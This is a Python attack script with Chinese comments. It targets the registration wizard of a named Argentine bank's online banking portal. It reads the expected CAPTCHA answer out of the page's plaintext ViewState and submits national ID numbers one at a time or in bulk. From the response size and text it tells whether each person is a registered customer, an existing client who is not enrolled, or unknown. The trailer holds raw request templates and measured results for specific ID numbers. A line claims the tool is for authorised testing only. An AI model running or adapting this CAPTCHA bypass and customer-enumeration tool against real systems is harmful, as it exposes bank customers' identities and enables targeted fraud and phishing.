#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Personas / ASP.NET WebForms legacy 注册向导 —— DNI 三态 oracle
入口: /Pages/UsersRegistration/UserRegistrationByQuestions.aspx

三态判据（实测回显）:
  A REGISTERED             ~50290B  「Ya estás registrado en el Online Banking.」
  B EXISTS_NOT_ENROLLED    ~47603B  「Paso 2 de 5」/「Clave de Canales」（需正确验证码）
  C NOT_FOUND              ~10195B  「An error occurred ... Reference Number error: ...」

关键点: 证件号状态判断先于验证码校验 —— 投错误验证码仍能看到 A 态真实状态。
仅用于授权测试。用法:
  python3 reg_wizard_dni_oracle.py 28284027 99999999 13500000
  python3 reg_wizard_dni_oracle.py --file dnis.txt [--sleep 1.0] [--wrong-captcha]
"""
import argparse
import base64
import re
import sys
import time
import urllib.parse

import requests  # 本机有 fake-ip/企业代理时必须 trust_env=False

URL = ("https://personas.supervielle.com.ar/"
       "Pages/UsersRegistration/UserRegistrationByQuestions.aspx")

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

COUNTRY_ES_AR = "080"   # CountryDropDownList：阿根廷
DOC_TYPE = "4"          # ddlDocumentType / DocumentTypeIndex：DNI

CAPTCHA_MARKERS = ["CapchaValidatortext", "CaptchaValidatortext"]


def hidden(html: str, name: str) -> str:
    for pat in (r'id="%s"[^>]*value="([^"]*)"', r'name="%s"[^>]*value="([^"]*)"'):
        m = re.search(pat % re.escape(name), html)
        if m:
            return m.group(1)
    return ""


def read_captcha(vs_b64: str):
    """从明文 ViewState 中取验证码期望值：<marker>\x05<len><plaintext>"""
    raw = base64.b64decode(urllib.parse.unquote(vs_b64.strip()) +
                           "=" * (-len(vs_b64.strip()) % 4))
    for mk in CAPTCHA_MARKERS:
        i = raw.find(mk.encode())
        if i < 0:
            continue
        p = i + len(mk)
        for off in (1, 2, 3):
            try:
                n = raw[p + off]
                v = raw[p + off + 1: p + off + 1 + n]
            except IndexError:
                continue
            if 1 <= n <= 16 and len(v) == n and re.fullmatch(rb"[A-Za-z0-9]+", v):
                return mk, v.decode()
    return None, None


def probe(session: requests.Session, dni: str, wrong_captcha: bool = False) -> str:
    g = session.get(URL, headers={"User-Agent": UA}, timeout=30, verify=False)
    vs = hidden(g.text, "__VIEWSTATE")
    ev = hidden(g.text, "__EVENTVALIDATION")
    gen = hidden(g.text, "__VIEWSTATEGENERATOR")
    if not vs:
        return "ERROR(no __VIEWSTATE, %dB)" % len(g.content)

    mk, code = read_captcha(vs)
    if wrong_captcha or not code:
        # 故意投错值：仍可区分 A(已注册) / C(查无)；B 态会被验证码拦在第1步
        cap = "ZZZZ9"
    else:
        cap = code

    data = {
        "__EVENTTARGET": "ctl00$MainHolder$btnNext",
        "__EVENTARGUMENT": "",
        "__VIEWSTATE": vs,
        "__EVENTVALIDATION": ev,
        "ctl00$MainHolder$Step1Control$CountryDropDownList": COUNTRY_ES_AR,
        "ctl00$MainHolder$Step1Control$ddlDocumentType": DOC_TYPE,
        "ctl00$MainHolder$Step1Control$DocumentTypeIndex": DOC_TYPE,
        "ctl00$MainHolder$Step1Control$DocumentationNumberTextBox": dni,
        "ctl00$MainHolder$Step1Control$CapchaValidator$TxtCpatcha": cap,
        "ctl00$MainHolder$Step1Control$chkTermAndCondictions": "on",
        "ctl00$MainHolder$btnNext.x": "10",
        "ctl00$MainHolder$btnNext.y": "10",
    }
    if gen:
        data["__VIEWSTATEGENERATOR"] = gen

    r = session.post(URL, data=data, timeout=30, verify=False,
                     headers={"User-Agent": UA,
                              "Content-Type": "application/x-www-form-urlencoded",
                              "Referer": URL})
    t = r.text
    if "Ya estás registrado en el Online Banking" in t:
        return "REGISTERED"
    if "Paso 2 de 5" in t or "Clave de Canales" in t:
        return "EXISTS_NOT_ENROLLED"
    if "Reference Number error" in t or len(r.content) < 20000:
        return "NOT_FOUND"
    return "UNKNOWN(%dB)" % len(r.content)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("dnis", nargs="*")
    ap.add_argument("--file", help="每行一个 DNI")
    ap.add_argument("--sleep", type=float, default=1.0)
    ap.add_argument("--wrong-captcha", action="store_true",
                    help="始终投错误验证码（只做存在性二分，最快）")
    a = ap.parse_args()

    dnis = list(a.dnis)
    if a.file:
        with open(a.file, encoding="utf-8") as f:
            dnis += [ln.strip() for ln in f if ln.strip()]
    if not dnis:
        sys.exit("用法: python3 reg_wizard_dni_oracle.py <DNI...> | --file dnis.txt")

    s = requests.Session()
    s.trust_env = False  # 关键：绕开本机代理，避免拿到代理页假 200

    for i, dni in enumerate(dnis):
        try:
            state = probe(s, dni, a.wrong_captcha)
        except Exception as e:                      # noqa: BLE001
            state = "ERROR(%s)" % e.__class__.__name__
        print("%s\t%s" % (dni, state))
        if i != len(dnis) - 1:
            time.sleep(a.sleep)


if __name__ == "__main__":
    main()

# ─────────────────────────────────────────────────────────────
# 原始请求骨架（实测，2026-11-09，task#3 / finding_id=380）
#
# GET /Pages/UsersRegistration/UserRegistrationByQuestions.aspx HTTP/1.1
# Host: personas.supervielle.com.ar
# User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0
# → 200, 49738B, __VIEWSTATE(8452B) / __VIEWSTATEGENERATOR=F2ACB47C / __EVENTVALIDATION
#
# POST 同上路径  Content-Type: application/x-www-form-urlencoded
# __EVENTTARGET=ctl00$MainHolder$btnNext
# __EVENTARGUMENT=
# __VIEWSTATE=<原样回填>
# __VIEWSTATEGENERATOR=<原样回填>
# __EVENTVALIDATION=<原样回填>
# ctl00$MainHolder$Step1Control$CountryDropDownList=080
# ctl00$MainHolder$Step1Control$ddlDocumentType=4
# ctl00$MainHolder$Step1Control$DocumentTypeIndex=4
# ctl00$MainHolder$Step1Control$DocumentationNumberTextBox=<DNI>
# ctl00$MainHolder$Step1Control$CapchaValidator$TxtCpatcha=<任意值或正确值>
# ctl00$MainHolder$Step1Control$chkTermAndCondictions=on
# ctl00$MainHolder$btnNext.x=10
# ctl00$MainHolder$btnNext.y=10
#
# 实测样本:
#   28284027, 错误码        → 50290B  Ya estás registrado en el Online Banking.
#   28511477, 错误码 ZZZZ9  → 50398B  Ya estás registrado + CaptchaErrorValidator
#   99999999, 正确码        → 47603B  Paso 2 de 5 / Clave de Canales
#   13500000 等 9 个随机 DNI→ 10193-10195B Reference Number error（通用错误页）
# ─────────────────────────────────────────────────────────────